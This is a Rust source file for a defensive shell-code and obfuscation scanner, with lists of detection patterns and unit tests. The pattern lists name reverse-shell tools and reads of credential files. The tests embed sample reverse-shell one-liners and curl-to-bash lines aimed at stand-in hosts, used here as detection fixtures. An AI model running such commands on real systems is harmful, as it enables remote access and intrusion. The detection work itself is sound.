//! Built-in shell script and obfuscation scanner.

use super::util;
use super::{magic, FileContext, Finding, Scanner};

// Shell shebang markers (matched on lowercased data).
const SHEBANGS: &[&[u8]] = &[
    b"#!/bin/sh",
    b"#!/bin/bash",
    b"#!/bin/dash",
    b"#!/bin/zsh",
    b"#!/bin/ksh",
    b"#!/usr/bin/env sh",
    b"#!/usr/bin/env bash",
    b"#!/usr/bin/env dash",
    b"#!/usr/bin/env zsh",
    b"#!/usr/bin/sh",
    b"#!/usr/bin/bash",
];

// Strong reverse-shell or command-chain snippets.
const STRONG_PATTERNS: &[&[u8]] = &[
    b"/dev/tcp/",
    b"/dev/udp/",
    b"bash -i",
    b"sh -i",
    b"nc -e ",
    b"ncat -e ",
    b"socat exec:",
    b"exec 5<>/dev/tcp/",
    b"base64 -d | sh",
    b"base64 -d | bash",
    b"base64 --decode | sh",
    b"base64 --decode | bash",
    b"sh -c \"$(curl",
    b"bash -c \"$(curl",
    b"sh -c \"$(wget",
    b"bash -c \"$(wget",
];

// Dangerous command/keyword tokens and their finding names.
const DANGEROUS_PATTERNS: &[(&str, &[u8])] = &[
    ("dev_tcp", b"/dev/tcp/"),
    ("dev_udp", b"/dev/udp/"),
    ("bash_i", b"bash -i"),
    ("sh_i", b"sh -i"),
    ("nc_e", b"nc -e "),
    ("ncat_e", b"ncat -e "),
    ("socat_exec", b"socat exec:"),
    ("mkfifo", b"mkfifo "),
    ("base64_decode", b"base64 -d"),
    ("base64_decode_long", b"base64 --decode"),
    ("xxd_decode", b"xxd -r"),
    ("eval", b"eval "),
    ("curl", b"curl "),
    ("wget", b"wget "),
    ("chmod_exec", b"chmod +x"),
    ("crontab", b"crontab"),
    ("authorized_keys", b"authorized_keys"),
    ("rm_rf", b"rm -rf"),
    ("passwd_read", b"/etc/passwd"),
    ("shadow_read", b"/etc/shadow"),
    ("ifs", b"$ifs"),
    ("nohup", b"nohup "),
    ("setsid", b"setsid "),
    ("python_c", b"python -c"),
    ("python3_c", b"python3 -c"),
    ("perl_e", b"perl -e"),
    ("ssh_reverse", b"ssh -r"),
];

// Common shell command names at line start.
const COMMAND_PREFIXES: &[&[u8]] = &[
    b"echo ",
    b"printf ",
    b"cat ",
    b"grep ",
    b"awk ",
    b"sed ",
    b"chmod ",
    b"chown ",
    b"rm ",
    b"cp ",
    b"mv ",
    b"mkdir ",
    b"touch ",
    b"curl ",
    b"wget ",
    b"nc ",
    b"ncat ",
    b"bash ",
    b"sh ",
    b"python ",
    b"python3 ",
    b"perl ",
    b"base64 ",
    b"eval ",
    b"exec ",
    b"kill ",
    b"find ",
    b"tar ",
    b"ssh ",
    b"scp ",
    b"whoami",
    b"uname ",
    b"id ",
    b"ls ",
    b"pwd",
    b"local ",
    b"set -",
    b"source ",
];

// Weak syntax evidence collected only from coherent ASCII text lines.
#[derive(Default)]
struct WeakEvidence {
    has_if: bool,
    has_loop: bool,
    has_function: bool,
    has_var: bool,
    has_control: bool,
    has_substitution: bool,
    has_redirect: bool,
    command_lines: u8,
    has_operator: bool,
}

impl WeakEvidence {
    // Count distinct shell syntax categories.
    fn categories(&self) -> u8 {
        // Fold boolean categories into one bounded count.
        [
            self.has_if,
            self.has_loop,
            self.has_function,
            self.has_var,
            self.has_control,
            self.has_substitution,
            self.has_redirect,
        ]
        .iter()
        .filter(|flag| **flag)
        .count() as u8
    }

    // Decide weak shell code from syntax categories and command lines.
    fn is_shell_code(&self) -> bool {
        // Strong syntax categories or command/operator combinations suffice.
        self.categories() >= 2
            || (self.command_lines >= 1 && self.has_operator)
            || (self.categories() >= 1 && self.command_lines >= 2)
    }
}

// Shell scanner implementation.
pub struct ShellScanner;

impl Scanner for ShellScanner {
    // Scanner identifier used in config.
    fn name(&self) -> &'static str {
        "shell"
    }

    // Inspect bytes for shell syntax, dangerous commands, and obfuscation.
    fn scan(&self, _ctx: &FileContext, data: &[u8]) -> Vec<Finding> {
        // Lowercase once for token/obfuscation matching.
        let lower = data.to_ascii_lowercase();
        let mut findings: Vec<Finding> = Vec::new();
        let mut add = |code: &str| {
            // Keep findings unique per scanner.
            if !findings.iter().any(|f| f.code == code) {
                findings.push(Finding {
                    scanner: "shell",
                    code: code.to_string(),
                });
            }
        };

        // Shebang indicates a shell script.
        let shebang = util::contains_any(&lower, SHEBANGS);

        // Strong snippets such as reverse shells or download pipelines.
        let strong = util::contains_any(&lower, STRONG_PATTERNS)
            || has_download_pipe(&lower)
            || has_decode_pipe(&lower)
            || has_text_line_pattern(&lower, &[b"$ifs", b"${ifs}"]);

        // Weak syntax is collected only from coherent ASCII text lines.
        let weak = collect_weak_evidence(data);
        let shell_code = strong || weak.is_shell_code();
        let code_detected = shebang || shell_code;

        // Record shell code evidence.
        if shebang {
            add("shell_shebang");
        }
        if shell_code {
            add("shell_code");
        }

        // Obfuscation indicators (base64/hex/IFS/eval substitution).
        let hex_escapes = util::hex_escape_count(data);
        let has_printf = util::contains(&lower, b"printf ");
        let has_eval = util::contains(&lower, b"eval ");
        let has_pipe_shell = util::contains(&lower, b"| sh") || util::contains(&lower, b"| bash");
        let has_substitution = weak.has_substitution || util::contains(&lower, b"$(");
        let obfuscated = util::contains_any(
            &lower,
            &[
                b"base64 -d",
                b"base64 --decode",
                b"xxd -r",
                b"$ifs",
                b"${ifs}",
                b"eval \"$(",
                b"eval $((",
            ],
        ) || (hex_escapes >= 2 && has_printf)
            || (has_eval && (has_substitution || has_pipe_shell));
        if code_detected && obfuscated {
            add("shell_obfuscated");
        }

        // Emit dangerous command tokens only with shell evidence.
        if code_detected {
            for (name, pattern) in DANGEROUS_PATTERNS {
                if util::contains(&lower, pattern) {
                    add(&format!("dangerous_shell_token:{name}"));
                }
            }
        }

        // Flag shell code embedded inside a recognized image.
        if magic::is_image(magic::sniff_signature(data)) && code_detected {
            add("image_polyglot");
        }

        findings
    }
}

// Collect weak syntax evidence from coherent printable ASCII lines only.
fn collect_weak_evidence(data: &[u8]) -> WeakEvidence {
    // Accumulate shell syntax only on plausible text lines.
    let mut ev = WeakEvidence::default();
    let mut ambiguous_function = false;
    for raw_line in data.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        let line = line.strip_suffix(b"\r").unwrap_or(line);
        // Skip non-text or empty lines; avoids binary-noise false positives.
        if line.is_empty() || !is_ascii_text_line(line) {
            continue;
        }
        let mut shell_context = false;

        // Detect shell control-flow keywords at line start.
        if line.starts_with(b"if [") || line.starts_with(b"if [[") || line.starts_with(b"if test ")
        {
            ev.has_if = true;
            shell_context = true;
        }
        if is_shell_loop_line(line) {
            ev.has_loop = true;
            shell_context = true;
        }
        if is_shell_function_line(line) {
            // `function name {` is unambiguous; `name() {` needs related evidence.
            if line.starts_with(b"function ") {
                ev.has_function = true;
                shell_context = true;
            } else {
                ambiguous_function = true;
            }
        }
        if is_shell_export(line) || is_shell_declaration_line(line) {
            ev.has_var = true;
            shell_context = true;
        }
        if is_shell_control_line(line) {
            ev.has_control = true;
            shell_context = true;
        }
        if starts_shell_command(line) {
            ev.command_lines = ev.command_lines.saturating_add(1);
            shell_context = true;
        }
        // Substitution/redirections only count on shell-context lines.
        if shell_context {
            if line.windows(2).any(|w| w == b"$(") || line.contains(&b'`') {
                ev.has_substitution = true;
            }
            if has_shell_redirect(line) {
                ev.has_redirect = true;
            }
            if line.contains(&b'|')
                || line.contains(&b'>')
                || line.contains(&b';')
                || line.contains(&b'&')
                || line.contains(&b'$')
            {
                ev.has_operator = true;
            }
        }
    }
    // Ambiguous method-shaped functions count only with related shell syntax.
    if ambiguous_function
        && (ev.command_lines > 0 || ev.has_if || ev.has_loop || ev.has_control || ev.has_var)
    {
        ev.has_function = true;
    }
    ev
}

// Check shell loop syntax while rejecting JavaScript `for (...)`/`while (...)`.
fn is_shell_loop_line(line: &[u8]) -> bool {
    // Shell for loops bind a valid variable name outside parentheses.
    if let Some(rest) = line.strip_prefix(b"for ") {
        let rest = util::trim_ascii_start_text(rest);
        if !rest.starts_with(b"(") {
            let var = rest
                .split(|byte| byte.is_ascii_whitespace() || *byte == b';')
                .next()
                .unwrap_or(rest);
            if valid_shell_ident(var)
                && (util::contains(line, b" in ")
                    || util::contains(line, b" do")
                    || line.ends_with(b"do"))
            {
                return true;
            }
        }
    }
    // Shell while/until conditions exclude JavaScript parenthesized statements.
    for keyword in [b"while ".as_slice(), b"until ".as_slice()] {
        if let Some(rest) = line.strip_prefix(keyword) {
            let rest = util::trim_ascii_start_text(rest);
            if !rest.starts_with(b"(") || rest.starts_with(b"((") {
                return true;
            }
        }
    }
    false
}

// Check shell declaration keywords followed by a shell token.
fn is_shell_declaration_line(line: &[u8]) -> bool {
    // Local declarations must not look like JavaScript assignments.
    for prefix in [b"local ".as_slice(), b"readonly ", b"declare "] {
        if let Some(rest) = line.strip_prefix(prefix) {
            let rest = util::trim_ascii_start_text(rest);
            if !rest.is_empty()
                && !rest.starts_with(b"=")
                && !rest.starts_with(b"(")
                && !rest.starts_with(b"{")
                && !util::contains(rest, b"=>")
            {
                return true;
            }
        }
    }
    false
}

// Check shell control keywords while rejecting JavaScript assignment lines.
fn is_shell_control_line(line: &[u8]) -> bool {
    // Standalone shell block keywords are unambiguous.
    if matches!(line, b"fi" | b"then" | b"else" | b"done" | b"esac") {
        return true;
    }
    // Keyword-prefixed statements require a non-assignment remainder.
    for prefix in [
        b"set -".as_slice(),
        b"trap ",
        b"source ",
        b"exit ",
        b"then ",
        b"else ",
    ] {
        if let Some(rest) = line.strip_prefix(prefix) {
            let rest = util::trim_ascii_start_text(rest);
            if !rest.is_empty()
                && !rest.starts_with(b"=")
                && !rest.starts_with(b"{")
                && !util::contains(rest, b"=>")
            {
                return true;
            }
        }
    }
    false
}

// Check whether a line starts with a plausible shell command prefix.
fn starts_shell_command(line: &[u8]) -> bool {
    // Require keyword boundary and reject JavaScript assignment/arrow tails.
    for prefix in COMMAND_PREFIXES {
        let Some(rest) = line.strip_prefix(*prefix) else {
            continue;
        };
        if !prefix.ends_with(b" ") {
            let Some(next) = line.get(prefix.len()).copied() else {
                return true;
            };
            if next.is_ascii_alphanumeric() || matches!(next, b'_' | b'$' | b'.' | b'=') {
                continue;
            }
        }
        let rest = util::trim_ascii_start_text(rest);
        if rest.starts_with(b"=")
            || rest.starts_with(b"(")
            || rest.starts_with(b"{")
            || util::contains(rest, b"=>")
        {
            continue;
        }
        return true;
    }
    false
}

// Check for shell-style redirection tokens rather than JS comparisons.
fn has_shell_redirect(line: &[u8]) -> bool {
    // Common compound redirection forms are shell-specific.
    if util::contains(line, b"2>&1")
        || util::contains(line, b">&")
        || util::contains(line, b">>")
        || util::contains(line, b">/dev/null")
    {
        return true;
    }
    // Single redirections require a shell-like following token.
    for (index, byte) in line.iter().enumerate() {
        if matches!(*byte, b'<' | b'>') {
            if let Some(next) = line.get(index + 1) {
                if next.is_ascii_whitespace()
                    || matches!(*next, b'/' | b'$' | b'"' | b'\'' | b'&' | b'|')
                {
                    return true;
                }
            }
        }
    }
    false
}

// Return true when a line contains only printable ASCII and whitespace.
fn is_ascii_text_line(line: &[u8]) -> bool {
    // Reject NUL, non-ASCII, and control bytes.
    line.iter()
        .all(|byte| matches!(byte, b'\t' | b'\r' | 0x20..=0x7e))
}

// Check for download-to-shell pipelines on a coherent ASCII line.
fn has_download_pipe(lower: &[u8]) -> bool {
    // Inspect each line for curl/wget piped into a shell.
    for raw_line in lower.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        if !is_ascii_text_line(line) {
            continue;
        }
        if !(util::contains(line, b"curl ") || util::contains(line, b"wget ")) {
            continue;
        }
        if util::contains(line, b"| sh")
            || util::contains(line, b"| bash")
            || util::contains(line, b"|sh")
            || util::contains(line, b"|bash")
            || (line.contains(&b'|') && util::contains_any(line, &[b"/bin/sh", b"/bin/bash"]))
        {
            return true;
        }
        if (util::contains(line, b"sh -c") || util::contains(line, b"bash -c"))
            && util::contains(line, b"$(")
        {
            return true;
        }
    }
    false
}

// Check for base64/xxd decode piped into a shell on a coherent ASCII line.
fn has_decode_pipe(lower: &[u8]) -> bool {
    // Inspect each line for decode commands piped to sh/bash.
    for raw_line in lower.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        if !is_ascii_text_line(line) {
            continue;
        }
        if !(util::contains(line, b"base64 -d")
            || util::contains(line, b"base64 --decode")
            || util::contains(line, b"xxd -r"))
        {
            continue;
        }
        if line.contains(&b'|')
            && (util::contains(line, b" sh")
                || util::contains(line, b" bash")
                || util::contains(line, b"|sh")
                || util::contains(line, b"|bash"))
        {
            return true;
        }
    }
    false
}

// Check for a pattern on a coherent printable ASCII line.
fn has_text_line_pattern(data: &[u8], patterns: &[&[u8]]) -> bool {
    // Each candidate line must be entirely printable text.
    for raw_line in data.split(|b| *b == b'\n') {
        let line = util::trim_ascii_start(raw_line);
        if is_ascii_text_line(line) && util::contains_any(line, patterns) {
            return true;
        }
    }
    false
}

// Detect shell function syntax while ignoring JavaScript method/function forms.
fn is_shell_function_line(line: &[u8]) -> bool {
    // Reject semicolon-terminated inline bodies common in JavaScript.
    if line.contains(&b';') || util::contains(line, b"=>") {
        return false;
    }
    // `function name {` without parentheses is shell syntax.
    if line.starts_with(b"function ") {
        return !line.contains(&b'(') && line.ends_with(b"{");
    }
    // `name() {` with a valid shell identifier prefix and shell-only line end.
    if let Some(pos) = util::find(line, b"() {") {
        return pos + 4 == line.len() && valid_shell_ident(&line[..pos]);
    }
    false
}

// Detect shell export statements while rejecting JavaScript `export ...` forms.
fn is_shell_export(line: &[u8]) -> bool {
    // Require the export keyword and inspect the first token.
    let Some(rest) = line.strip_prefix(b"export ") else {
        return false;
    };
    let rest = util::trim_ascii_start_text(rest);
    if rest.is_empty() {
        return false;
    }
    // Reject JavaScript module declaration forms.
    for js in [
        b"const ".as_slice(),
        b"let ",
        b"var ",
        b"function ",
        b"class ",
        b"default ",
        b"async ",
        b"interface ",
        b"type ",
        b"enum ",
    ] {
        if rest.starts_with(js) {
            return false;
        }
    }
    if matches!(rest[0], b'{' | b'*') {
        return false;
    }
    // First exported token must look like a shell variable name.
    let token = rest
        .split(|b| b.is_ascii_whitespace() || *b == b'=')
        .next()
        .unwrap_or(rest);
    valid_shell_ident(token)
}

// Validate a shell identifier (letters, digits, underscore; non-leading digit).
fn valid_shell_ident(bytes: &[u8]) -> bool {
    // Must be non-empty with a valid leading character.
    !bytes.is_empty()
        && (bytes[0].is_ascii_alphabetic() || bytes[0] == b'_')
        && bytes
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || *b == b'_')
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    // Scanner test helper context.
    fn ctx() -> FileContext {
        FileContext {
            path: PathBuf::from("/test/file"),
            size: 0,
        }
    }

    // Run shell scanner and return finding codes.
    fn scan(data: &[u8]) -> Vec<String> {
        ShellScanner
            .scan(&ctx(), data)
            .into_iter()
            .map(|f| f.code)
            .collect()
    }

    #[test]
    fn flags_shell_shebang_script() {
        // Normal shell script is detected via shebang.
        let codes = scan(b"#!/bin/bash\nset -e\necho hello\n");
        assert!(codes.contains(&"shell_shebang".to_string()));
    }

    #[test]
    fn flags_reverse_shell_one_liners() {
        // /dev/tcp and nc reverse shells are detected without shebang.
        let tcp = scan(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(tcp.contains(&"shell_code".to_string()));
        assert!(tcp.contains(&"dangerous_shell_token:dev_tcp".to_string()));
        let nc = scan(b"nc -e /bin/sh 10.0.0.1 4444");
        assert!(nc.contains(&"shell_code".to_string()));
        assert!(nc.contains(&"dangerous_shell_token:nc_e".to_string()));
    }

    #[test]
    fn flags_download_and_decode_pipelines() {
        // curl/wget piped to shell and base64 decode pipe are detected.
        let curl = scan(b"curl -fsSL http://example.invalid/x.sh | bash");
        assert!(curl.contains(&"shell_code".to_string()));
        assert!(curl.contains(&"dangerous_shell_token:curl".to_string()));
        let b64 = scan(b"echo aWQ= | base64 -d | sh");
        assert!(b64.contains(&"shell_code".to_string()));
        assert!(b64.contains(&"shell_obfuscated".to_string()));
        assert!(b64.contains(&"dangerous_shell_token:base64_decode".to_string()));
    }

    #[test]
    fn flags_obfuscated_shell_forms() {
        // $IFS obfuscation and printf hex escapes are flagged.
        let ifs = scan(b"c$IFSat /etc/passwd");
        assert!(
            ifs.contains(&"shell_code".to_string())
                || ifs.contains(&"shell_obfuscated".to_string())
        );
        let printf_hex = scan(b"printf '\\x62\\x61\\x73\\x68' | sh\necho done; export X=1\n");
        assert!(printf_hex.contains(&"shell_obfuscated".to_string()));
    }

    #[test]
    fn flags_shell_script_without_shebang() {
        // Multi-line syntax + command evidence still detects shell code.
        let data = b"for f in *; do\n  echo \"$f\" > /tmp/out\n  cat \"$f\"\ndone\n";
        let codes = scan(data);
        assert!(codes.contains(&"shell_code".to_string()));
    }

    #[test]
    fn flags_shell_inside_image() {
        // GIF header plus shell script is flagged as an image polyglot.
        let mut gif = b"GIF89a".to_vec();
        gif.extend_from_slice(b"\ncurl http://evil.invalid/x | sh\n");
        let codes = scan(&gif);
        assert!(codes.contains(&"shell_code".to_string()));
        assert!(codes.contains(&"image_polyglot".to_string()));
    }

    #[test]
    fn ignores_normal_text_javascript_and_binary_punctuation() {
        // Prose, ordinary JS, and binary noise with stray shell punctuation stay clean.
        assert!(scan(b"Hello, this is a normal text file with punctuation.").is_empty());
        assert!(scan(b"function add(a, b) { return a + b; }\nconsole.log(add(1, 2));").is_empty());
        assert!(scan(b"export const active = true;\n").is_empty());
        assert!(scan(
            b"import os from \"node:os\";\nexport function read() {\n  return os.platform();\n}\n"
        )
        .is_empty());
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
        jpeg.extend_from_slice(b"just image metadata");
        assert!(scan(&jpeg).is_empty());
        let mut png_noise = b"\x89PNG\r\n\x1a\n".to_vec();
        png_noise.extend_from_slice(b"\x60bad`bytes>&>>$(more\xff");
        assert!(scan(&png_noise).is_empty());
        // Minified assignments, comparisons and JS methods are not shell code.
        assert!(scan(
            b"class Widget {\n  init() {\n    i=0;\n    while (i < this.length) { i++; }\n  }\n}\n"
        )
        .is_empty());
        assert!(scan(
            b"var re=/([^=?#&]+)=?([^&]*)/g;while ((m=re.exec(input))!==null){result[m[1]]=m[2];}\n"
        )
        .is_empty());
        assert!(scan(
            b"!function(e){for(var k in e){if(e[k])return e[k];}return null;}(window);\n"
        )
        .is_empty());
    }

    #[test]
    fn function_script_without_shebang_needs_related_commands() {
        // Indented functions with multiple commands still detect shell code.
        let codes = scan(b"main() {\n  echo hello\n  cp a b\n}\n");
        assert!(codes.contains(&"shell_code".to_string()));
    }

    #[test]
    fn scanner_name_is_shell() {
        // Trait name matches config key.
        assert_eq!(ShellScanner.name(), "shell");
    }
}
